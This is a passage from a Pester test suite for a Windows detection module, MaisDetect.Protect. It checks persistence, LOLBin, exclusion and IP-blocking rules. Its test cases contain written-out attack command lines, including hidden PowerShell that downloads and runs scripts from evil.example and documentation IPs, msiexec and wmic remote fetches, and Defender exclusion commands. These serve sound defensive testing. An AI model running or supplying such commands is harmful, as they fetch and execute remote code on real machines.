            [void](Invoke-MDNetworkFinding -Achado @('porta', '3389', '203.0.113.7') -Policy $pol -Estado $e); Invoke-MDCloudMinute -Policy $pol -Estado $e
            Save-MDSilence $e; $e = New-MDRuleState
            [void](Invoke-MDNetworkFinding -Achado @('porta', '3389', '203.0.113.8') -Policy $pol -Estado $e); Invoke-MDCloudMinute -Policy $pol -Estado $e
            $i = @((Get-MDRegistro -Regra 35).Itens); $i.Count | Should -Be 1; $i[0].Acao | Should -Be 'Só observou'
        }
    }
    It 'agente de backup: avisa parado há 5 minutos e removido; não na atualização' {
        InModuleScope MaisDetect.Protect {
            $script:MDSentinelModo = 'nativo'; $script:svT = @([pscustomobject]@{ Name = 'VeeamBackupSvc'; DisplayName = 'Veeam Backup Service'; Status = 'Running' })
            Mock Get-Service { $script:svT }; Mock Get-MDRegistryValue { @{ Existe = $true; Valor = 2 } }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            Invoke-MDCloudMinute -Policy $pol -Estado $e
            $script:svT[0].Status = 'Stopped'; 1..4 | ForEach-Object { Invoke-MDCloudMinute -Policy $pol -Estado $e }
            $script:svT[0].Status = 'Running'; Invoke-MDCloudMinute -Policy $pol -Estado $e
            @((Get-MDRegistro -Regra 34).Itens).Count | Should -Be 0
            $script:svT = @(); $e = New-MDRuleState; 1..6 | ForEach-Object { Invoke-MDCloudMinute -Policy $pol -Estado $e }
            $i = @((Get-MDRegistro -Regra 34).Itens); $i.Count | Should -Be 1; $i[0].Mensagem | Should -Match 'foi removido'
        }
    }
    It 'arquivo de chave: o dono no bloco de notas e o ssh não contam; programa estranho conta' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState; $a = 'C:\Users\joao\.ssh\id_rsa'
            Invoke-MDKeyFileRead -Evento @('x', $a, 'C:\Windows\System32\OpenSSH\ssh.exe', 'M\joao') -Policy $pol -Estado $e | Should -Be ''
            Invoke-MDKeyFileRead -Evento @('x', $a, 'C:\Windows\notepad.exe', 'M\joao') -Policy $pol -Estado $e | Should -Be ''
            Invoke-MDKeyFileRead -Evento @('x', $a, 'C:\Program Files\Veeam\Agent.exe', 'NT\SYSTEM') -Policy $pol -Estado $e | Should -Be ''
            Invoke-MDKeyFileRead -Evento @('x', $a, 'C:\Windows\notepad.exe', 'M\outro') -Policy $pol -Estado $e | Should -Be 'Só observou'
            Invoke-MDKeyFileRead -Evento @('x', $a, 'C:\Temp\x.exe', 'M\joao') -Policy $pol -Estado $e | Should -Be 'Só observou'
        }
    }
    It 'regra 41: bloqueia o IP de fora, respeita rede liberada, essencial, Observar e o limite' {
        InModuleScope MaisDetect.Protect {
            Mock Sync-MDIpBlockRules { 1 }
            $pol = Get-MDDefaultPolicy; $pol.Allowlist = @('198.51.100.0/24'); $pol.Regras.Essenciais = @('203.0.113.50'); $e = New-MDRuleState; $e.Locais = @('10.0.1.4')
            $it = { param($ip, $id) [pscustomobject]@{ Id = $id; Ip = $ip; Interno = $false; Maquina = 'SRV01'; IpsMaquina = @('10.0.2.9'); Motivo = 'x'; Horas = 24 } }
            Invoke-MDCentralBlock -Item (& $it '203.0.113.9' 'a') -Policy $pol -Estado $e | Should -Be 'Bloqueou'
            Invoke-MDCentralBlock -Item (& $it '198.51.100.9' 'b') -Policy $pol -Estado $e | Should -Be 'Só registrou'
            Invoke-MDCentralBlock -Item (& $it '203.0.113.50' 'c') -Policy $pol -Estado $e | Should -Be 'Só registrou'
            Invoke-MDCentralBlock -Item (& $it '10.0.1.4' 'd') -Policy $pol -Estado $e | Should -Be ''
            $script:MDCentralFila.Count | Should -Be 0   # o que veio da Central não volta para ela
            $e.Central.Horas = @(1..100 | ForEach-Object { Get-Date })
            Invoke-MDCentralBlock -Item (& $it '203.0.113.10' 'e') -Policy $pol -Estado $e | Should -Be ''
            $e.Central.Horas = @(); $pol.Regras.Estagios = [pscustomobject]@{ '41' = 'Observar' }
            Invoke-MDCentralBlock -Item (& $it '203.0.113.11' 'f') -Policy $pol -Estado $e | Should -Be 'Só observou'
            @(Get-MDAction | Where-Object Tipo -eq 'BloqueioIP').Count | Should -Be 1
            # Liberado na Central: desfaz aqui
            Invoke-MDCentralAnswer -Resposta ([pscustomobject]@{ Liberar = @([pscustomobject]@{ Id = 'a'; Ip = '203.0.113.9' }); Cursor = 7; Serie = 's' }) -Policy $pol -Estado $e
            @(Get-MDAction | Where-Object Tipo -eq 'BloqueioIP').Count | Should -Be 0; $e.Central.Cursor | Should -Be 7
        }
    }
    It 'regra 41 com IP interno: só na mesma rede' {
        InModuleScope MaisDetect.Protect {
            Test-MDSameNetwork -Minhas @('10.0.1.4') -Delas @('10.0.200.9') | Should -BeTrue
            Test-MDSameNetwork -Minhas @('10.0.1.4') -Delas @('10.1.1.4', '192.168.0.1') | Should -BeFalse
            Test-MDSameNetwork -Minhas @('203.0.113.4') -Delas @('203.0.113.9') | Should -BeFalse
        }
    }
    It 'aviso da Central: só a máquina principal manda o alerta; Desligado não mostra' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            $v = { param($p, $r) [pscustomobject]@{ Avisos = @([pscustomobject]@{ Id = 'x'; Regra = $r; Texto = 'A conta adm entrou em 3 máquinas.'; Origens = @('10.0.0.9'); Principal = $p }) } }
            Invoke-MDCentralAnswer -Resposta (& $v $false 40) -Policy $pol -Estado $e; @((Get-MDRegistro -Regra 40).Itens).Count | Should -Be 0
            Invoke-MDCentralAnswer -Resposta (& $v $true 40) -Policy $pol -Estado $e; @((Get-MDRegistro -Regra 40).Itens)[0].Acao | Should -Be 'Só observou'
            $pol.Regras.Estagios = [pscustomobject]@{ '42' = 'Desligado' }
            Invoke-MDCentralAnswer -Resposta (& $v $true 42) -Policy $pol -Estado $e; @((Get-MDRegistro -Regra 42).Itens).Count | Should -Be 0
        }
    }
    It 'sem a Central, as regras 40 a 42 dizem que estão sem efeito' {
        $r = @(Get-MDRule); @($r | Where-Object { $_.Id -ge 40 -and $_.Nota -match 'não está ligada à Central' }).Count | Should -Be 3
    }
}

Describe 'Persistência e disfarce (43 a 51)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null
        InModuleScope MaisDetect.Protect { $script:MDRefazerFontes = $false }
    }
    It 'início suspeito (<S>): <C>' -ForEach @(
        @{ S = $true; C = 'powershell -w hidden -c "iwr http://203.0.113.9/a.ps1 -OutFile a.ps1"' }
        @{ S = $true; C = 'powershell.exe -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA' }
        @{ S = $true; C = 'mshta.exe javascript:a=1' }, @{ S = $true; C = 'wscript.exe "C:\Users\joao\AppData\Local\Temp\x.vbs"' }, @{ S = $true; C = 'cmd /c C:\Users\Public\x.bat' }, @{ S = $true; C = '\\203.0.113.5\s\a.exe' }
        @{ S = $false; C = '"C:\Program Files\Empresa\app.exe" /tray' }, @{ S = $false; C = 'C:\Windows\system32\userinit.exe,' }, @{ S = $false; C = 'powershell.exe -File C:\Scripts\backup.ps1' }
        @{ S = $false; C = 'C:\Windows\system32\cmd.exe /q /c del /q "C:\Users\joao\AppData\Local\Microsoft\OneDrive\x\update.exe"' }, @{ S = $false; C = 'rundll32.exe C:\Windows\System32\x.dll,Start' }, @{ S = $false; C = '' }
    ) { InModuleScope MaisDetect.Protect -Parameters @{ C = $C; S = $S } { [bool](Test-MDSuspectLaunch $C) | Should -Be $S } }

    It 'regra 43: o que já existia é base, o novo suspeito é retirado e o Desfazer não alerta de novo' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy; $pol.Regras.Estagios = [pscustomobject]@{ '43' = 'Ativado' }; $e = New-MDRuleState
            $novo = { param($n, $c, $raiz) [pscustomobject]@{ Tipo = 'Inicializacao'; Nome = $n; Comando = $c; Local = "$raiz\Run"; Extra = ''; Raiz = $raiz } }
            $script:itens = @((& $novo 'velho' 'mshta.exe javascript:a=1' 'HKLM:\SOFTWARE'))
            Mock Get-MDAutorunItem { $script:itens }; Mock Get-MDWmiTrigger { }
            Mock Remove-MDPersistItem { @{ Tipo = 'Inicializacao'; Nome = $Item.Nome; Comando = $Item.Comando; Local = $Item.Local; Extra = '' } }; Mock Restore-MDPersistItem { }
            Invoke-MDPersistMinute -Policy $pol -Estado $e
            $script:itens += (& $novo 'bom' '"C:\Program Files\a\a.exe"' 'HKLM:\SOFTWARE')
            $script:itens += (& $novo 'antigo do usuário' 'mshta.exe javascript:b=1' 'Registry::HKEY_USERS\S-1\SOFTWARE')
            Invoke-MDPersistMinute -Policy $pol -Estado $e
            Should -Invoke Remove-MDPersistItem -Times 0
            $script:itens += (& $novo 'mau' 'mshta.exe javascript:c=1' 'HKLM:\SOFTWARE')
            Invoke-MDPersistMinute -Policy $pol -Estado $e
            Should -Invoke Remove-MDPersistItem -Times 1 -Exactly
            $r = @((Get-MDRegistro -Tipo 'Regra').Itens | Where-Object Regra -eq 43)
            $r.Count | Should -Be 1; $r[0].Acao | Should -Be 'Retirou'; $r[0].Mensagem | Should -Match "'mau'"; $r[0].Alvo | Should -Match '^linha\|'
            $a = @(Get-MDAction | Where-Object Tipo -eq 'ItemInicializacao'); $a.Count | Should -Be 1
            [void](Undo-MDAction -Id $a[0].Id -Confirm:$false)
            Should -Invoke Restore-MDPersistItem -Times 1 -Exactly
            Invoke-MDPersistMinute -Policy $pol -Estado (New-MDRuleState)
            Should -Invoke Remove-MDPersistItem -Times 1 -Exactly
        }
    }
    It 'regra 43 em Observar não mexe em nada' {
        InModuleScope MaisDetect.Protect {
            $script:itens = @(); Mock Get-MDAutorunItem { $script:itens }; Mock Get-MDWmiTrigger { }; Mock Remove-MDPersistItem { }
            $b = @{ 'raiz|R' = $true }; Save-MDBase 'inicio' $b
            $script:itens = @([pscustomobject]@{ Tipo = 'Inicializacao'; Nome = 'mau'; Comando = 'mshta javascript:1'; Local = 'R\Run'; Extra = ''; Raiz = 'R' })
            Invoke-MDPersistMinute -Policy (Get-MDDefaultPolicy) -Estado (New-MDRuleState)
            @((Get-MDRegistro).Itens | Where-Object { $_.Regra -eq 43 -and $_.Acao -eq 'Só observou' }).Count | Should -Be 1
            Should -Invoke Remove-MDPersistItem -Times 0
        }
    }
    It 'regra 43: Shell do Winlogon volta ao valor anterior, nunca é apagado' {
        InModuleScope MaisDetect.Protect {
            Mock Set-ItemProperty { }; Mock Remove-MDPersistItem { }; Mock Get-MDWmiTrigger { }
            $pol = Get-MDDefaultPolicy; $pol.Regras.Estagios = [pscustomobject]@{ '43' = 'Ativado' }; $e = New-MDRuleState
            $script:itens = @([pscustomobject]@{ Tipo = 'Winlogon'; Nome = 'Shell'; Comando = 'explorer.exe'; Local = 'W'; Extra = ''; Raiz = 'R' }); Mock Get-MDAutorunItem { $script:itens }
            Invoke-MDPersistMinute -Policy $pol -Estado $e
            $script:itens[0].Comando = 'explorer.exe, C:\x\a.exe'
            Invoke-MDPersistMinute -Policy $pol -Estado $e
            Should -Invoke Set-ItemProperty -Times 1 -Exactly -ParameterFilter { $Name -eq 'Shell' -and $Value -eq 'explorer.exe' }
            Should -Invoke Remove-MDPersistItem -Times 0
        }
    }
    It 'regra 44: tarefa local suspeita avisa, a normal não' {
        InModuleScope MaisDetect.Protect {
            $e = New-MDRuleState; $pol = Get-MDDefaultPolicy; $d = @{ TaskName = '\Pasta\Tarefa'; SubjectDomainName = 'PC'; SubjectUserName = 'joao' }
            Invoke-MDLocalTask -Dados $d -Comando '"C:\Program Files\a\a.exe" /x' -Policy $pol -Estado $e | Should -Be ''
            Invoke-MDLocalTask -Dados $d -Comando 'powershell -c "iwr http://203.0.113.9/a.ps1 -OutFile a.ps1"' -Policy $pol -Estado $e | Should -Be 'Só observou'
            Mock Remove-MDPersistItem { @{ Tipo = 'Tarefa'; Nome = $Item.Nome; Local = $Item.Local; Comando = $Item.Comando; Extra = '' } }
            $pol.Regras.Estagios = [pscustomobject]@{ '44' = 'Ativado' }
            Invoke-MDLocalTask -Dados $d -Comando 'mshta javascript:1' -Policy $pol -Estado $e | Should -Be 'Retirou'
            Should -Invoke Remove-MDPersistItem -Times 1 -Exactly -ParameterFilter { $Item.Nome -eq 'Tarefa' -and $Item.Local -eq '\Pasta\' }
        }
    }
    It 'regra 45: gatilho antigo comum só registra, o suspeito e o novo avisam uma vez' {
        InModuleScope MaisDetect.Protect {
            $g = { param($n, $c) [pscustomobject]@{ Nome = $n; Filtro = 'f'; Tipo = 'CommandLineEventConsumer'; Local = 'root/subscription'; Comando = $c } }
            $script:gat = @((& $g 'inventario' 'C:\Program Files\a\a.exe'), (& $g 'antigo mau' 'mshta javascript:1'))
            Mock Get-MDAutorunItem { }; Mock Get-MDWmiTrigger { $script:gat }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            Invoke-MDPersistMinute -Policy $pol -Estado $e
            $script:gat += (& $g 'novo' 'C:\Program Files\b\b.exe'); $e.ProxWmi = [datetime]::MinValue
            Invoke-MDPersistMinute -Policy $pol -Estado $e; $e.ProxWmi = [datetime]::MinValue; Invoke-MDPersistMinute -Policy $pol -Estado $e
            $r = @((Get-MDRegistro).Itens | Where-Object Regra -eq 45)
            @($r | Where-Object Acao -eq 'Só registrou').Count | Should -Be 1
            @($r | Where-Object Acao -eq 'Avisou').Count | Should -Be 2
        }
    }
    It 'regra 46: tira o Debugger da tela de login, com volta' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDRegValue { if ($Chave -like 'HKLM:\SOFTWARE\Microsoft\*\sethc.exe') { return @{ Debugger = 'cmd.exe' } }; if ($Chave -like '*\utilman.exe') { return @{ Debugger = 'systray.exe' } }; return @{} }
            Mock Remove-MDPersistItem { @{ Tipo = 'Inicializacao'; Nome = $Item.Nome; Comando = $Item.Comando; Local = $Item.Local; Extra = '' } }
            $e = New-MDRuleState
            Invoke-MDLoginScreenMinute -Policy (Get-MDDefaultPolicy) -Estado $e
            Should -Invoke Remove-MDPersistItem -Times 1 -Exactly
            $r = @((Get-MDRegistro).Itens | Where-Object Regra -eq 46); $r.Count | Should -Be 1; $r[0].Acao | Should -Be 'Desfez a troca'; $r[0].Gravidade | Should -Be 'Critico'
        }
    }
    It 'regra 47: avisa só na primeira vez e nunca o que já estava instalado' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            $p = { param($n) [pscustomobject]@{ Nome = $n; Pai = ''; PaiPid = 0; Linha = $n; Caminho = "C:\x\$n"; Usuario = 'PC\joao'; UsuarioAlvo = ''; Pid = 0; LogonId = '' } }
            Invoke-MDProcessRule -Processo (& $p 'AnyDesk.exe') -Policy $pol -Estado $e | Should -Be ''
            Save-MDBase 'remoto' @{ 'TeamViewer' = $true }
            Invoke-MDProcessRule -Processo (& $p 'TeamViewer_Service.exe') -Policy $pol -Estado $e | Should -Be ''
            Invoke-MDProcessRule -Processo (& $p 'AnyDesk.exe') -Policy $pol -Estado $e | Should -Be 'Só observou'
            Invoke-MDProcessRule -Processo (& $p 'AnyDesk.exe') -Policy $pol -Estado (New-MDRuleState) | Should -Be ''
            Get-MDRemoteToolName 'notepad.exe' | Should -Be ''; Get-MDRemoteToolName 'meshagent64.exe' | Should -Be 'MeshAgent'
        }
    }
    It 'regra 48: exclusões antigas viram base, a nova avisa e diz quem foi' {
        InModuleScope MaisDetect.Protect {
            $script:exc = @('pasta ou arquivo|D:\Banco'); Mock Get-MDAvExclusion { $script:exc }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            Invoke-MDExclusionMinute -Policy $pol -Estado $e
            @((Get-MDRegistro).Itens | Where-Object Acao -eq 'Só registrou').Count | Should -Be 1
            $cmd = [pscustomobject]@{ Nome = 'powershell.exe'; Pai = ''; PaiPid = 0; Linha = 'powershell Add-MpPreference -ExclusionPath D:\Outra'; Caminho = ''; Usuario = 'PC\joao'; UsuarioAlvo = ''; Pid = 0; LogonId = '' }
            Invoke-MDProcessRule -Processo $cmd -Policy $pol -Estado $e | Should -Be ''
            $script:exc += 'pasta ou arquivo|D:\Outra'; Invoke-MDExclusionMinute -Policy $pol -Estado $e
            $script:exc += 'pasta ou arquivo|C:\Users\Public'; Invoke-MDExclusionMinute -Policy $pol -Estado $e
            Invoke-MDExclusionMinute -Policy $pol -Estado $e
            $r = @((Get-MDRegistro).Itens | Where-Object { $_.Regra -eq 48 -and $_.Acao -eq 'Avisou' })
            $r.Count | Should -Be 2
            $n = @($r | Where-Object Mensagem -match 'D:\\Outra')[0]; $n.Gravidade | Should -Be 'Alerta'; $n.Usuario | Should -Be 'PC\joao'
            @($r | Where-Object Mensagem -match 'Public')[0].Gravidade | Should -Be 'Critico'
        }
    }
    It 'regra <R>: <L>' -ForEach @(
        @{ R = 49; N = 'certutil.exe'; L = 'certutil -decode a.txt a.exe' }, @{ R = 49; N = 'regsvr32.exe'; L = 'regsvr32 /s C:\Users\joao\AppData\Local\Temp\x.dll' }
        @{ R = 49; N = 'rundll32.exe'; L = 'rundll32.exe C:\Users\Public\x.dll,Start' }, @{ R = 49; N = 'msiexec.exe'; L = 'msiexec /q /i http://evil.example/a.msi' }
        @{ R = 49; N = 'wmic.exe'; L = 'wmic os get /format:"http://evil.example/a.xsl"' }, @{ R = 49; N = 'wscript.exe'; L = 'wscript C:\Users\joao\Downloads\nota.vbs' }
        @{ R = 50; N = 'cmd.exe'; P = 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE'; L = 'cmd /c dir' }, @{ R = 50; N = 'powershell.exe'; P = 'EXCEL.EXE'; L = 'powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(''http://evil.example/a'')"' }
        @{ R = 50; N = 'rundll32.exe'; P = 'EXCEL.EXE'; L = 'rundll32 C:\Users\Public\x.dll,A' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ N = $N; P = "$P"; L = $L; R = $R } {
            $d = Test-MDProcessRule -LsassPid 712 -Processo ([pscustomobject]@{ Nome = $N; Pai = $P; Linha = $L; Caminho = ''; Usuario = '' })
            $d.Regra | Should -Be $R; $d.Pausar | Should -BeTrue
        }
    }
    It 'uso normal não dispara: <L>' -ForEach @(
        @{ N = 'certutil.exe'; L = 'certutil -hashfile a.exe SHA256' }, @{ N = 'certutil.exe'; L = 'certutil -store my' }, @{ N = 'regsvr32.exe'; L = 'regsvr32 /s "C:\Program Files\a\a.dll"' }, @{ N = 'msiexec.exe'; L = 'msiexec /i C:\Instaladores\a.msi /qn' }
        @{ N = 'rundll32.exe'; L = 'rundll32.exe C:\Windows\system32\spool\DRIVERS\x64\3\x.dll,Monitor'; P = 'WINWORD.EXE' }, @{ N = 'splwow64.exe'; L = 'C:\Windows\splwow64.exe 8192'; P = 'WINWORD.EXE' }, @{ N = 'chrome.exe'; L = 'chrome.exe https://site'; P = 'OUTLOOK.EXE' }
        @{ N = 'wscript.exe'; L = 'wscript C:\Scripts\login.vbs' }, @{ N = 'net.exe'; L = 'net start eventlog' }, @{ N = 'wevtutil.exe'; L = 'wevtutil sl Security /ms:4194304000' }
    ) { InModuleScope MaisDetect.Protect -Parameters @{ N = $N; L = $L; P = "$P" } { Test-MDProcessRule -LsassPid 712 -Processo ([pscustomobject]@{ Nome = $N; Pai = $P; Linha = $L; Caminho = ''; Usuario = '' }) | Should -BeNullOrEmpty } }

    It 'regra 50 pausa o prompt, nunca o Word' {
        InModuleScope MaisDetect.Protect {
            Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'abc' } }
            $p = [pscustomobject]@{ Nome = 'cmd.exe'; Pai = 'WINWORD.EXE'; PaiPid = 10; Linha = 'cmd /c whoami'; Caminho = ''; Usuario = 'PC\joao'; UsuarioAlvo = ''; Pid = 4321; LogonId = '' }
            Invoke-MDProcessRule -Processo $p -Policy (Get-MDDefaultPolicy) -Estado (New-MDRuleState) | Should -Be 'Pausou o programa'
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 4321 }
        }
    }
    It 'regra 51: só na segunda conferência seguida, religa e refaz a escuta' {
        InModuleScope MaisDetect.Protect {
            $script:par = 'parado'; Mock Test-MDEventLogService { $script:par }; Mock Restore-MDEventLogService { $script:par = ''; $script:MDRefazerFontes = $true; $true }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            Invoke-MDEventLogMinute -Policy $pol -Estado $e; Should -Invoke Restore-MDEventLogService -Times 0
            Invoke-MDEventLogMinute -Policy $pol -Estado $e; Should -Invoke Restore-MDEventLogService -Times 1 -Exactly
            $script:MDRefazerFontes | Should -BeTrue
            @((Get-MDRegistro).Itens | Where-Object Regra -eq 51)[0].Acao | Should -Be 'Religou'
        }
    }
    It 'o alvo é estável: número que muda não conta, comando diferente conta' {
        InModuleScope MaisDetect.Protect {
            $a = Get-MDLineTarget 'x' 'cmd /c gera.exe 2025-12-01'; $a | Should -Be (Get-MDLineTarget 'x' '"cmd" /c  gera.exe 2025-12-28')
            $a | Should -Not -Be (Get-MDLineTarget 'x' 'cmd /c outro.exe 2025-12-01')
            Get-MDLineTarget 'x' 'curl http://10.0.0.1' | Should -Not -Be (Get-MDLineTarget 'x' 'curl http://10.0.0.2')
        }
    }
}

Describe 'Aprendizado e Recomendações' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null
        '{ "ClientId": "x" }' | Set-Content (Join-Path $env:MAISDETECT_HOME 'policy.json')
        InModuleScope MaisDetect.Protect {
            $script:MDPerfil = $null; $script:MDPerfilSalvo = [datetime]::MinValue
            # Perfil com N dias corridos e L dias ligada
            function script:Perfil($n, $l) { $s = New-MDBehaviorState; $s.Inicio = (Get-Date).AddDays(-$n).ToString('yyyy-MM-dd'); for ($i = 0; $i -lt $l; $i++) { $s.Dias[(Get-Date).AddDays(-$i).ToString('yyyy-MM-dd')] = $true }; $script:MDPerfil = $s; Save-MDBehaviorProfile -Agora }
            # Disparo gravado em outro dia
            function script:Disparo($regra, $alvo, $diasAtras, $hora = 3, $acao = 'Só observou') {
                $q = (Get-Date).Date.AddDays(-$diasAtras).AddHours($hora)
                Write-MDRegistro -Tipo 'Regra' -Regra $regra -Gravidade 'Alerta' -Acao $acao -Mensagem "disparo $regra" -Alvo $alvo -Quando $q.ToString('o')
                $h = Join-Path (Get-MDRegistroFolder) ((Get-Date).ToString('yyyy-MM-dd') + '.jsonl'); $d = Join-Path (Get-MDRegistroFolder) ($q.ToString('yyyy-MM-dd') + '.jsonl')
                if ($h -ne $d) { $ls = @([IO.File]::ReadAllLines($h)); [IO.File]::AppendAllText($d, $ls[-1] + "`r`n"); $r = @($ls | Select-Object -First ($ls.Count - 1)); if ($r) { [IO.File]::WriteAllLines($h, [string[]]$r) } else { Remove-Item $h } }
            }
        }
    }
    AfterAll { InModuleScope MaisDetect.Protect { $script:MDPerfil = $null; Remove-Item function:Perfil, function:Disparo -ErrorAction SilentlyContinue } }

    It 'pronto só com 14 dias corridos e 10 ligada: <N> e <L> = <P>' -ForEach @(@{ N = 13; L = 13; P = $false }, @{ N = 14; L = 9; P = $false }, @{ N = 14; L = 10; P = $true }) {
        InModuleScope MaisDetect.Protect -Parameters @{ N = $N; L = $L; P = $P } { Perfil $N $L; (Get-MDLearningStatus).Pronto | Should -Be $P }
    }
    It 'regra crítica nos 14 dias deixa o aprendizado sujo; só registro não' {
        InModuleScope MaisDetect.Protect {
            Perfil 20 14; Disparo 14 '' 2 3 'Só registrou'; (Get-MDLearningStatus).Sujo | Should -BeFalse
            Write-MDRegistro -Tipo 'Ransomware' -Regra 21 -Mensagem 'x'; (Get-MDLearningStatus).Sujo | Should -BeFalse; Disparo 14 '' 2; $s = Get-MDLearningStatus; $s.Sujo | Should -BeTrue; $s.Motivo | Should -Match 'regra 14'
        }
    }
    It 'grava, relê, limita e recomeça se o arquivo quebrar' {
        InModuleScope MaisDetect.Protect {
            Add-MDBehaviorSample -Tipo Programa -Caminho 'C:\A\a.exe' -Quando (Get-Date).AddDays(-1); Add-MDBehaviorSample -Tipo Internet -Caminho 'c:\a\A.exe'
            Add-MDBehaviorSample -Tipo Logon -Conta 'EMPRESA\Maria' -Ip '10.0.0.7' -Quando ([datetime]'2025-12-22 08:30'); Add-MDBehaviorSample -Tipo Logon -Conta 'PC01$' -Ip '10.0.0.7'
            Add-MDBehaviorSample -Tipo Envio -Caminho 'C:\A\a.exe' -Bytes 5GB
            Save-MDBehaviorProfile -Agora; $s = Read-MDBehaviorProfile
            $s.Programas.Count | Should -Be 1; $s.Programas['c:\a\a.exe'].Dias | Should -Be 2; $s.Programas['c:\a\a.exe'].Internet | Should -BeTrue
            $s.Contas.Count | Should -Be 1; $s.Contas['maria'].Horas[8] | Should -Be 1; $s.Contas['maria'].DiasSemana[1] | Should -Be 1; $s.Contas['maria'].Origens.ContainsKey('10.0.0.7') | Should -BeTrue
            ($s.Envio['c:\a\a.exe'].Dias.Values | ForEach-Object { $_ } | Measure-Object -Maximum).Maximum | Should -Be 5GB
            $t = @{ a = @{ Ultimo = '2025-01-01' }; b = @{ Ultimo = '2025-02-01' }; c = @{ Ultimo = '2025-03-01' } }; Limit-MDBehaviorTable $t 2; $t.ContainsKey('a') | Should -BeFalse; $t.Count | Should -Be 2
            '{quebrado' | Set-Content (Join-Path (Get-MDRegistroFolder) 'comportamento.json'); (Read-MDBehaviorProfile).Programas.Count | Should -Be 0
        }
    }
    It 'liberação exata cala a regra; outro alvo e regra crítica não' {
        InModuleScope MaisDetect.Protect {
            Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'abc' } }
            $x = Add-MDRuleException -Regra 37 -Alvo 'linha|a|1' -Rotulo 'script do backup'; $pol = Import-MDPolicy; $e = New-MDRuleState
            Invoke-MDRuleHit -Regra 37 -Policy $pol -Estado $e -Texto 'x' -ProcessId 999 -Alvo 'linha|a|1' | Should -Be ''
            Invoke-MDRuleHit -Regra 37 -Policy $pol -Estado $e -Texto 'x' -ProcessId 999 -Alvo 'linha|a|1' | Should -Be ''
            Should -Invoke Suspend-MDProcess -Times 0
            @((Get-MDRegistro).Itens | Where-Object Acao -eq 'Liberado').Count | Should -Be 1
            (Read-MDExceptionUse).ContainsKey($x.Id) | Should -BeTrue
            Invoke-MDRuleHit -Regra 37 -Policy $pol -Estado $e -Texto 'x' -ProcessId 999 -Alvo 'linha|a|2' | Should -Be 'Pausou o programa'
            { Add-MDRuleException -Regra 24 -Alvo 'a' } | Should -Throw
            Set-MDRule -Estagios @{ 12 = 'Ativado' } -Confirm:$false | Out-Null
            @((Import-MDPolicy).Regras.Excecoes).Count | Should -Be 1
            Remove-MDRuleException -Id $x.Id | Out-Null; @((Import-MDPolicy).Regras.Excecoes | Where-Object { $_ }).Count | Should -Be 0
        }
    }
    It 'limite de envio vale só no horário, mesmo passando da meia-noite' {
        InModuleScope MaisDetect.Protect {
            Set-MDUploadLimit -Caminho 'C:\B\bkp.exe' -Bytes 8GB -De 22 -Ate 6 | Out-Null; $pol = Import-MDPolicy
            Get-MDUploadLimit -Caminho 'c:\b\BKP.exe' -Policy $pol -Quando ([datetime]'2025-12-28 02:00') | Should -Be 8GB
            Get-MDUploadLimit -Caminho 'C:\B\bkp.exe' -Policy $pol -Quando ([datetime]'2025-12-28 14:00') | Should -Be 0
            Mock Get-MDUploadLimit { 8GB }
            Invoke-MDNetworkFinding -Achado @('envio', '10', 'C:\B\bkp.exe', '203.0.113.5', [string]5GB, '1') -Policy $pol -Estado (New-MDRuleState) | Should -Be ''
            Mock Get-MDUploadLimit { 0 }
            Invoke-MDNetworkFinding -Achado @('envio', '10', 'C:\B\bkp.exe', '203.0.113.5', [string]5GB, '1') -Policy $pol -Estado (New-MDRuleState) | Should -Be 'Só observou'
            { Set-MDUploadLimit -Caminho 'C:\B\b.exe' -Bytes 90GB -De 1 -Ate 2 } | Should -Throw
        }
    }
    It 'janela do relógio' {
        InModuleScope MaisDetect.Protect { (Get-MDHourWindow @(23, 0, 1)) -join ',' | Should -Be '23,3'; (Get-MDHourWindow @(2)) -join ',' | Should -Be '2,1'; (Get-MDHourWindow @(8, 10)) -join ',' | Should -Be '8,3' }
    }
    It 'libera o que se repete em dias diferentes; não o de um dia só nem o crítico' {
        InModuleScope MaisDetect.Protect {
            Perfil 20 14
            1..10 | ForEach-Object { Disparo 37 'linha|backup' $_; Disparo 37 'linha|backup' $_ 4 }; 1..12 | ForEach-Object { Disparo 49 'linha|hoje' 1 }
            $r = @(Update-MDRecommendation | Where-Object Tipo -eq 'liberar'); $r.Count | Should -Be 1; $r[0].Alvo | Should -Be 'linha|backup'; $r[0].Vezes | Should -Be 20; $r[0].Afrouxa | Should -BeTrue
            @((Import-MDPolicy).Regras.Excecoes | Where-Object { $_ }).Count | Should -Be 0
            1..6 | ForEach-Object { Disparo 14 'prog|x' $_ }
            $r = @(Update-MDRecommendation); @($r | Where-Object Tipo -eq 'liberar').Count | Should -Be 0; @($r | Where-Object Tipo -eq 'ativar').Count | Should -BeGreaterThan 0
            @($r | Where-Object Regra -eq 49).Count | Should -Be 0
        }
    }
    It 'antes dos 14 dias não sugere nada, e nunca mais de 10' {
        InModuleScope MaisDetect.Protect { Perfil 5 5; @(Update-MDRecommendation).Count | Should -Be 0; Perfil 20 14; @(Update-MDRecommendation).Count | Should -Be 10 }
    }
    It 'aplicar e desfazer devolvem a política idêntica: <T>' -ForEach @(@{ T = 'liberar' }, @{ T = 'ativar' }, @{ T = 'limite' }, @{ T = 'retirar' }) {
